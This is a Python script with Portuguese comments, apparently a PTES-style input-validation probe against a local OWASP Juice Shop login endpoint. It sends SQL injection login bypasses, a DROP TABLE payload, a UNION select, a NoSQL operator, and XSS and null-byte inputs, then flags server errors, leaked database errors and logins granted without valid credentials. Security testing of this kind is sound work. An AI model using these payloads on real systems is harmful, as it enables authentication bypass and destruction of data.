"""
Verificacao defensiva de validacao de entrada no endpoint de login,
no estilo de sondagem ampla do PTES (Vulnerability Analysis /
Technical Guidelines).

Diferente da variante WSTG (que rotula cada payload por tecnica de SQL
Injection), aqui o fluxo e UNICO: uma lista variada de entradas
estruturalmente invalidas ou com caracteres especiais e enviada em
sequencia, e o script apenas reporta quais causaram comportamento
anomalo (erro 500, vazamento de stack trace/erro de banco, ou
autenticacao concedida sem credencial valida) versus comportamento
esperado (rejeicao controlada).
"""

import requests

BASE_URL = "http://localhost:3000"
LOGIN_ENDPOINT = f"{BASE_URL}/rest/user/login"
TIMEOUT = 10

LEAK_MARKERS = [
    "sequelize", "sqlite", "syntax error", "stacktrace", "at Object.",
    "at Function.", "node_modules", "SQLITE_ERROR",
]

# Lista ampla e variada de entradas estruturalmente invalidas / com
# caracteres especiais, sem classificacao por tecnica (estilo PTES).
PROBE_INPUTS = [
    {"email": "' OR 1=1--", "password": "x"},
    {"email": "admin@juice-sh.op'--", "password": "x"},
    {"email": "\"; DROP TABLE Users;--", "password": "x"},
    {"email": "' OR ''='", "password": "' OR ''='"},
    {"email": "", "password": ""},
    {"email": None, "password": None},
    {"email": ["admin@juice-sh.op"], "password": "x"},
    {"email": "admin@juice-sh.op", "password": {"$gt": ""}},
    {"email": "a" * 5000, "password": "x"},
    {"email": "admin@juice-sh.op<script>alert(1)</script>", "password": "x"},
    {"email": "admin@juice-sh.op\x00", "password": "x"},
    {"email": "' union select 1,2,3-- -", "password": "x"},
]


def check_leak(body_text):
    lowered = body_text.lower()
    return [m for m in LEAK_MARKERS if m.lower() in lowered]


def main():
    print("Sondagem ampla de validacao de entrada (estilo PTES) - /rest/user/login")
    print(f"Endpoint alvo: {LOGIN_ENDPOINT}\n")

    anomalies = []
    expected = []

    for payload in PROBE_INPUTS:
        try:
            resp = requests.post(LOGIN_ENDPOINT, json=payload, timeout=TIMEOUT)
            status = resp.status_code
            body = resp.text
            leaks = check_leak(body)
            logged_in = status == 200 and '"authentication"' in body

            is_anomaly = status == 500 or len(leaks) > 0 or logged_in
            tag = "ANOMALO" if is_anomaly else "esperado"

            print(f"[{tag}] input={payload!r} -> status={status} leaks={leaks} "
                  f"logged_in={logged_in}")

            record = {"input": payload, "status": status, "leaks": leaks, "logged_in": logged_in}
            if is_anomaly:
                anomalies.append(record)
            else:
                expected.append(record)
        except requests.RequestException as exc:
            print(f"[ERRO DE CONEXAO] input={payload!r} -> {exc}")
            anomalies.append({"input": payload, "status": None, "leaks": [], "logged_in": False, "error": str(exc)})

    print("\n" + "=" * 70)
    print("RELATORIO FINAL (fluxo unico, sondagem PTES)")
    print("=" * 70)
    print(f"Entradas testadas: {len(PROBE_INPUTS)}")
    print(f"Comportamento esperado (rejeicao controlada): {len(expected)}")
    print(f"Comportamento anomalo (erro 500 / vazamento / bypass de login): {len(anomalies)}")
    if anomalies:
        print("\nDetalhe das entradas anomalas:")
        for a in anomalies:
            print(f"  - {a}")


if __name__ == "__main__":
    main()
